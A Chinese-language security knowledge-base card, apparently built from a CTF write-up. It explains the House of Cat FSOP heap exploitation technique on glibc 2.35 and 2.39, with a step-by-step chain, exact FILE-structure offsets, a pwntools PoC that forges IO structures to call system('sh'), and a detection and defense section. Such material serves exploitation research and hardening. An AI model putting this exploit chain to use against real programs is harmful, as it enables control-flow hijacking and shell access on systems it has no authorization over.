---
id: binary-pwn-heap-house-of-cat-glibc239-fsop-lock-mode-leftover
title: House of Cat 的 glibc 2.39 FSOP 适配：伪造 FILE 补 _lock 过 _IO_flockfile，并用链首节点 write_base 给 _IO_wfile_seekoff 第 4 参数 mode 留非零残值
type: scenario
domain: binary
path: binary/pwn/heap
technique: house-of-cat-glibc239-fsop-lock-mode-adaptation
tags:
- pwn
- heap
- glibc
- glibc235
- glibc239
- io-file
- fsop
- house-of-cat
- wide-vtable
- io-list-all
- largebin-attack
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1146
  verified_at: '2026-12-13T10:38:28+08:00'
  notes: 已对照原文全文核对，原文无图片；2.35 单节点自指伪造与 2.39 _lock、mode 残值两处差异与原文一致，PoC 为原文结构整理未复跑
url: /docs/binary/pwn/heap/binary-pwn-heap-house-of-cat-glibc239-fsop-lock-mode-leftover/
draft: false
kb_aliases:
- House of Cat 2.39 适配
- _IO_flockfile 要求 _lock 可写
- _IO_wfile_seekoff 第四参数 mode 残值
- do_ftell_wide 提前返回
- _IO_wfile_jumps+0x30 FSOP
- _wide_vtable 无校验劫持
- wide_data 自指伪造
- _IO_list_all largebin attack
---

## 一句话结论

House of Cat 的 FSOP 版本把伪造 FILE 的 vtable 设为 `_IO_wfile_jumps+0x30`，使 FSOP 调用的 `_IO_OVERFLOW` 槽位（vtable+0x18）正好落在真实的 `_IO_wfile_seekoff`（`_IO_wfile_jumps+0x48`），后者以非零 mode 进入后经 `_IO_switch_to_wget_mode` 走 `fp->_wide_data->_wide_vtable->__overflow`——`_wide_vtable` 不受 2.24+ 的 vtable 范围校验，可指到伪造区直接 call `system`，且 `rdi` 就是 FILE 首地址（放 `"  sh"`）；从 glibc 2.35 迁到 2.39 要补两处：伪造 FILE 的 `_lock`（+0x88）必须指向可写内存以过 `_IO_flockfile`，且 `_IO_wfile_seekoff` 的第 4 参数 mode 实际是 `_IO_flush_all` 比较分支在 rcx 里残留的 write_base 值，为 0 会直接 `return do_ftell_wide(fp)`，需让链表首节点（带正常 vtable 的中转伪造 FILE）的 +0x20 为非零，把残值带进真正触发节点。

## 原理

- **结构布局**：所有 IO 流都是 `_IO_FILE_plus` = `_IO_FILE`（0x0~0xd0）+ vtable 指针（+0xd8）。`_IO_FILE._wide_data` 在 +0xa0；`_IO_wide_data` 的 `_IO_write_base`/`_IO_write_ptr` 在 +0x18/+0x20，其末尾 `_wide_vtable` 在 +0xe0。
- **vtable 错位绕过**：glibc 2.24 起 `_IO_vtable_check` 校验 `FILE.vtable` 是否落在 `__libc_IO_vtables` 段内。House of Cat 沿用 House of Emma 的"偏移修改"思路：vtable 仍指向段内合法的 `_IO_wfile_jumps`，但加偏移 +0x30；FSOP 回调用的是 vtable 的 `__overflow` 槽（+0x18），于是实际调用 `_IO_wfile_jumps+0x48` 处的 `_IO_wfile_seekoff`，而不是任何被重点防范的条目。
- **FSOP 进入条件**：`exit → _IO_cleanup → _IO_flush_all(_lockp)` 遍历 `_IO_list_all`，对每个 fp 判断：`(fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)`（第一分支）或 `(_IO_vtable_offset(fp)==0 && fp->_mode > 0 && fp->_wide_data->_IO_write_ptr > fp->_wide_data->_IO_write_base)`（第二分支），成立则 `_IO_OVERFLOW(fp, EOF)`。
- **seekoff → switch_to_wget_mode**：`_IO_wfile_seekoff` 开头 `if (mode == 0) return do_ftell_wide(fp);`；mode 非零时计算 `was_writing = (wide_data->_IO_write_ptr > wide_data->_IO_write_base) || _IO_in_put_mode(fp)`，为真则调 `_IO_switch_to_wget_mode(fp)`；后者在同样条件成立时执行 `_IO_WOVERFLOW(fp, WEOF)`，宏展开为 `((FILE*)fp)->_wide_data->_wide_vtable->__overflow(fp, WEOF)`——第二次间接调用取的是 `_wide_vtable`，不在 vtable 段校验范围内，可任意伪造。
- **自指伪造（省内存）**：令 `_wide_data = fp+8`，则 `wide_data+0x18/+0x20` 恰好是 FILE 的 `+0x20/+0x28`，只需在 FILE 内放 `+0x20=0、+0x28=1` 即满足两处 `write_ptr > write_base`；再令 `wide_data->_wide_vtable = fp+0xa0`，`+0xa0+0x18 = +0xb8` 处放 `system`，`+0x00` 放 `"  sh"`，调用时 `rdi=fp` 即 `system("  sh")`（前导空格被 sh 忽略）。
- **2.39 差异一（_lock）**：2.39 的 `_IO_flush_all` 在遍历时对每个 fp 调 `_IO_flockfile(fp)`（genops.c:698），会解引用 `_lock`（+0x88）；`_lock` 为 0 时在 `_IO_flush_all+341` 处崩溃。伪造 FILE（包括链首中转节点）的 +0x88 都要填一个可写地址（如堆地址）。
- **2.39 差异二（mode 残值）**：`_IO_OVERFLOW(fp, EOF)` 只传两个参数，`_IO_wfile_seekoff` 的第 4 参数 mode 来自 ecx 里遗留的寄存器值：`_IO_flush_all` 第一分支比较时执行 `mov rcx, [fp+0x20]`（write_base）并 `cmp [fp+0x28], rcx`，该 rcx 会残留到随后的 vtable 调用。若走第二分支的伪造节点自身 write_base=0、且第一分支因 `mode > 0` 被短路而不重载 rcx，则 ecx 沿用前一个链表节点的 write_base；为 0 时 `mode == 0` 短路进 `do_ftell_wide`，链断。故 2.39 需要一个链表首节点：+0x20 填 2（非零残值来源）、+0x68 填 chain 指向真正伪造 FILE、+0xc0 填 -1（不满足触发条件、跳过自身）、+0xd8 填正常 vtable、+0x88 填可写 lock。
- **为什么成立（本质）**：vtable 校验只保护 `FILE.vtable`，`_wide_vtable` 是 `_IO_wide_data` 内的独立指针，未纳入校验；合法表 `_IO_wfile_jumps` 内部存在能走到 `_wide_vtable` 间接调用的合法函数，借道即可把"被校验的调用"换装成"未校验的调用"。
- **触发方式选择**：2.35 下还可用 `__malloc_assert`（sysmalloc 失败路径）触发 IO 链，2.39 下该方式失效，本文改用 `exit` 的 FSOP。

## 触发条件

- glibc 2.35 可直接用单节点伪造；glibc 2.39 需按上述补 `_lock` 与非零 mode 残值，且 `__malloc_assert` 触发不可用，必须走 FSOP（exit 等）。
- 具备"任意写一个可控地址"的能力（本文用 UAF + largebin attack 改 `_IO_list_all`，测试环境是带 double free/overflow/UAF 的菜单堆题，且只假定 UAF）。
- 能泄露 libc 地址（算 `_IO_wfile_jumps`、system）与堆地址（布置伪造结构与链接）。
- 程序存在 puts 等会走 IO 链的函数且能触发刷新（exit）。

## 利用步骤

1. 泄露 libc 与堆地址。
2. largebin attack 将 `_IO_list_all` 指向堆上的伪造结构。
3. 2.35：单个伪造 FILE：`+0x00="  sh"`、`+0x18=0`、`+0x20=0`、`+0x28=1`、`+0xa0=fp+8`、`+0xb8=system`、`+0xc0=0`、`+0xd8=_IO_wfile_jumps+0x30`、`+0xe8=fp+0xa0`。
4. 2.39：双节点——首节点 `+0x20=2`、`+0x68=next`、`+0x88=heap`、`+0xc0=-1`、`+0xd8=正常 vtable`；第二节点在 2.35 布局基础上 `+0x88=heap`、`+0xc0=1`（走 wide 分支）。
5. 程序 exit → `_IO_flush_all` → `_IO_OVERFLOW` → `_IO_wfile_seekoff(mode=残值)` → `_IO_switch_to_wget_mode` → `_IO_WOVERFLOW` → `call [fp+0xb8]=system`，`rdi=fp` 指向 `"  sh"`，拿 shell。

## PoC

```python
from pwn import *
# 前提：libc/heap 已泄露；largebin attack 已把 _IO_list_all 指向 io_payload0
# （原文未给出 largebin 部分的具体代码，以下为文中 2.39 伪造结构的整理）

io_payload0 = flat({
    0x20: p64(2),                 # write_base 残值 → _IO_wfile_seekoff 第4参数 mode=2
    0x68: p64(new_fp),            # _chain → 真正的伪造 FILE
    0x88: p64(heap),              # _lock：_IO_flockfile 需要可写地址
    0xc0: p32(0xffffffff),        # _mode=-1：本节点不触发 _IO_OVERFLOW
    0xd8: p64(normal_vtable),     # 合法 vtable
}, filler=b"\x00")

io_payload = flat({
    0x00: b"  sh\x00",            # rdi = fp → system 的参数
    0x18: p64(0),
    0x20: p64(0),                 # 同时是 wide_data(fp+8)._IO_write_base
    0x28: p64(1),                 # 同时是 wide_data(fp+8)._IO_write_ptr（1 > 0）
    0x88: p64(heap),              # _lock
    0xa0: p64(new_fp + 8),        # _wide_data 自指
    0xb8: p64(libc.sym.system),   # _wide_vtable+0x18 = __overflow
    0xc0: p32(1),                 # _mode>0 → 走第二分支
    0xd8: p64(libc.sym._IO_wfile_jumps + 0x30),  # +0x18 槽 → _IO_wfile_seekoff(+0x48)
    0xe8: p64(new_fp + 0xa0),     # wide_data._wide_vtable = fp+0xa0
}, filler=b"\x00")
# 2.35 单节点版：去掉 io_payload0，_IO_list_all 直指 io_payload，且 +0xc0 置 0
# 触发：exit() → _IO_flush_all → _IO_OVERFLOW → _IO_wfile_seekoff → _IO_switch_to_wget_mode → system
```

原文以 gdb 验证了 2.35/2.39 两条链的实际调用（`_IO_wfile_seekoff` 入口 `test ecx,ecx`、`_IO_flush_all+217` 的 `mov rcx,[rbx+0x20]` 残值来源、`call [rax+0x18]` 命中 system）；PoC 为原文构造整理，未复跑。

## 变体与关联

- **与库内 House of Cat 核心卡的关系**：`binary-pwn-heap-house-of-cat-wfile-seekoff-wide-vtable-bypass-vtable-check` 覆盖 2.24~2.32 的通用链与 setcontext 栈迁移载荷；本卡聚焦 2.35 直调 `system`（self-overlap `_wide_data`、`rdi=fp`）及其迁到 2.39 的两处构造差异（`_IO_flockfile` 的 `_lock`、第 4 参数 mode 的寄存器残值）。
- **触发入口变体**：2.35 还有 `__malloc_assert`（stderr 覆盖）入口，2.39 失效；FSOP（`_IO_list_all`）两版本均可用。
- **载荷变体**：`_wide_vtable+0x18` 可放 `system`（rdi 指向命令串），也可放 `setcontext+61` 做栈迁移到 ORW（见核心卡）。
- **同源技巧**：House of Emma 的 `_IO_cookie_jumps` 偏移修改、House of Apple2 的 `_IO_wfile_overflow` 链路，均属"vtable 硬化后改走未校验函数表"同一思路。
- **版本边界**：2.39 的 `_IO_flush_all` 增加了 `_IO_flockfile`、`__malloc_assert` 触发失效；字段偏移与 `setcontext` 入口也会随版本变化，跨版本必须重新核对。

## 检测与防御

- **加固**：对 `_IO_wide_data._wide_vtable` 同样做 `__libc_IO_vtables` 范围/完整性校验；对 `_IO_list_all` 等关键全局做写保护；升级 glibc 并在 `_IO_flush_all` 中校验 `_lock` 指向。
- **检测**：退出/刷新前 `_IO_list_all` 指向堆地址、伪造 FILE 的 vtable 为 `_IO_wfile_jumps+0x30` 等错位值、`_lock`（+0x88）指向堆、`_wide_data` 指向 FILE 自身附近（self-overlap）、`_wide_vtable` 落在堆/非 libc 区、`_mode`/`_flags` 与正常流不符；控制流出现 `_IO_wfile_seekoff` 从 `_IO_flush_all` 的非文件偏移调用。
- **缓解**：RELRO/PIE/ASLR 不能阻止该控制流劫持，需结合 CFI、堆元数据完整性与 IO 结构指针来源校验。
